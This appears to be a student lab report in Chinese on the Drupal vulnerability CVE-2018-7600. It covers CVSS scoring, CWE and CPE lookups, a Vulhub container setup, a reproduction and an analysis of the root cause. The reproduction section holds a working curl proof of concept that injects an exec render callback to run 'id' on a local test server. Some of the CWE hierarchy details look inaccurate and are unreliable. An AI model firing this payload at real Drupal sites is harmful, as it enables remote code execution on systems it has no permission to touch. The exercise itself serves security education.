## 实验一
### 1. 请利用搜索引擎，自行对比 CVSS v2、v3、v4 之间的演化过程和区别。

**CVSS v2.0（2007.6）：**
细化了评分粒度，明确了各评分指标的定义，能够更精确地反映不同漏洞的特征。
引入时效性评估和环境评估指标，为基础指标做补充。

**CVSS v3.0（2015.6）：**
新增用户交互（UI）和必要权限（PR）两个指标，为攻击复杂度（AC）指标引入了新的取值。
新增Scope (S) 指标来处理漏洞存在于一个系统但影响另一个系统的情形。

**CVSS v3.1（2019.6）：**
并未引入新的指标，但对标准给出了更清晰的解释，增加了易用性。

**CVSS v4.0（2023.10.31）：**
新的指标命名，为强调CVSS并不等同于CVSS基础分，FIRST重新定义了新的评分术语体系。
增加新指标Attack Requirements，在CVSS 3.1规范中，单一的攻击复杂度指标涵盖了过多场景，例如对需要绕过地址随机化或破解密钥等攻击难度较大的漏洞，与只需多次重复攻击以命中竞争条件的漏洞，采用同等的High评级进行打分，显然是不合理的。为细化评分粒度，CVSS 4.0从CVSS 3.1原有的Attack Complexity指标中单独标拆分出了Attack Requirements指标。
Recovery ® 描述了系统在受到攻击后恢复服务的能力（即韧性），这里主要指性能和可用性的恢复。

CVSS 4.0更像是一次中规中矩的优化更新，并没有提出革命性的新概念，但的的确确解决了上代标准中广受诟病的几个问题，让评分过程更加清晰明了，并且增加了标准对不同应用场景的适应性。

### 2. 使用 CVSS 计算器分别计算 CVE-2018-7600 的 CVSS v2、v3、v4 的 CVSS评分
![](cvev2评分.png)
![](cvev3评分.png)
![](cvev4评分.png)
### 3. 关于 CVE-2018-7600 的 CWE 编号请回答以下问题：
#### CVE-2018-7600 的 CWE 编号是什么？有什么含义？
 CWE-20: Improper Input Validation
 描述了当软件不正确地验证输入数据时可能发生的问题。如果输入验证不充分或完全缺失，攻击者可以利用这一点来制造输入数据，从而导致未经授权的代码执行、数据泄漏、服务拒绝等一系列安全问题。
#### CVE-2018-7600 的 CWE 编号从属于哪些CWE编号？（请列举至少三个）
CWE-116: Improper Encoding or Escaping of Output
CWE-706: Use of Incorrectly-Resolved Name or Reference
CWE-707: Improper Neutralization
CWE-710: Improper Adherence to Coding Standards
#### 请给出该 CVE 编号从根节点到该节点再到其所有子节点的完整CWE从属关系（到该 CWE 节点的一层子节点即可）。该 CWE 类型可以通过哪些漏洞挖掘方法发现？（请列举至少三个）还有哪些其他漏洞与 CVE-2018-7600 的 CWE 编号相同？（请列举至少三个）
                    +----------------------------+
                  | CWE-664: 访问控制问题       |
                  +----------------------------+
                                  |
                                  |
                                  V
                  +----------------------------+
                  | CWE-20: 不恰当的输入验证    |
                  +----------------------------+
                 /        |         \        \         \
                /         |          \        \         \
               V          V           V        V         V
     +----------------+  +---------+ +-------+ +------+ +------------------+
     | CWE-78: 命令注入 |  | CWE-79: XSS | | CWE-89: SQL注入 | | CWE-120: 缓冲区溢出 | | CWE-134: 使用格式字符串 |
     +----------------+  +---------+ +-------+ +------+ +------------------+

**挖掘方法：**
静态应用程序安全测试（SAST）
动态应用程序安全测试（DAST）
模糊测试（Fuzzing）
手动代码审查和渗透测试
交互式应用程序安全测试（IAST）

**编号相同漏洞：**
CVE-2017-8831
CVE-2017-1001000
CVE-2017-1001001

### 4. 关于 CVE-2018-7600 的 CPE 信息请回答以下问题：
#### 该漏洞的受影响软件有哪些？
#### 该漏洞的受影响软件的那些版本收到了影响
如图：
![](软件影响.png)
![](版本影响.png)
### 5. 关于 CVE-2018-7600 的 References 信息请回答以下问题：该漏洞的漏洞利用脚本有哪些？（请给出至少两个漏洞利用脚本及其对应的网站链接）请给出该漏洞的漏洞原理分析博客/网站？请给出至少两个博客或网站链接）
**利用脚本：**
Metasploit模块
Exploit-DB
**网站链接：**
https://www.secrss.com/articles/2003
https://www.yisu.com/jc/497777.html
## 实验二
### 1. 构建完成 CVE-2018-7600 容器环境，并回答以下问题：
![](获取项目并切换目录.png)
#### 逐行分析 CVE-2018-7600 的 docker-compose.yml 文件，并进一步找出构建其基础镜像的 Dockerfile。
```bash
docker-compose up -d
```
![](启动容器.png)
![](访问yml文件.png)
### 2. 容器启动后，进入 drupal 的管理页面，安装并配置完成 drupal。
![](配置drupal.png)
![](完成配置.png)
### 3. 基于 Vulhub 中的 PoC，复现 CVE-2018-7600 漏洞。
#### 使用curl发送请求
```bash
curl -i 'http://127.0.0.1:8080/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax' \
--data 'form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id' \
-H 'Host: your-ip:8080' \
-H 'Accept-Encoding: gzip, deflate' \
-H 'Accept: */*' \
-H 'Accept-Language: en' \
-H 'User-Agent: Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)' \
-H 'Connection: close' \
-H 'Content-Type: application/x-www-form-urlencoded' \
--verbose
```
![](运行curl.png)
![](连接到localhost.png)
![](最终执行了id命令.png)
### 4. 基于你从 CVE-2018-7600 的 References 信息中找到的 PoC，复现 CVE2018-7600 漏洞。
![](访问CVE详情.png)
![](获取相关链接.png)
![](github中获取poc.png)
![](进行复现.png)
## 实验三
### 1. 请基于搜索引擎，或 Vulhub 中的信息，或你从 NVD 中获取到的 CVE2018-7600 信息，找到一份你喜欢的漏洞分析报告，完成以下问题：
选取报告：https://www.secrss.com/articles/2003
#### 根据报告判断漏洞类型。
CVE-2018-7600是一个远程代码执行（RCE）漏洞。这种类型的漏洞允许攻击者远程执行服务器上的任意代码，通常会导致网站完全被控制。
####  根据报告分析漏洞产生原理。
Drupal 7和8的版本中存在一个缺陷，涉及到Drupal核心模块中对用户输入的不当处理。具体来说，这个问题存在于Drupal的Form API中，用于构建Drupal表单的结构和处理机制。攻击者可以通过特制的请求利用这个漏洞，该请求在表单渲染过程中触发了未经验证和未经消毒的表单数组键，从而导致了代码执行。
### 2. 请根据你分析出来的漏洞原理，找到产生该漏洞的原始代码文件及其中具体的代码位置。
如图：
![](报告1.png)
![](报告2.png)
![](报告3.png)
![](报告4.png)
### 3. 【扩展】请自由发挥，思考一下问题：
#### 如何从 drupal 的开源仓库中，找到修复 CVE-2018-7600 对应的 commit 的记录？
##### drupal的开源仓库为：https://git.drupalcode.org/project/drupal
![](官方库.png)
#### 如何找到哪一次 commit 第一次引入了 CVE-2018-7600 漏洞？
![](查找检索关键词.png)
查询到检索关键词为：SA-CORE-2018
![](commit.png)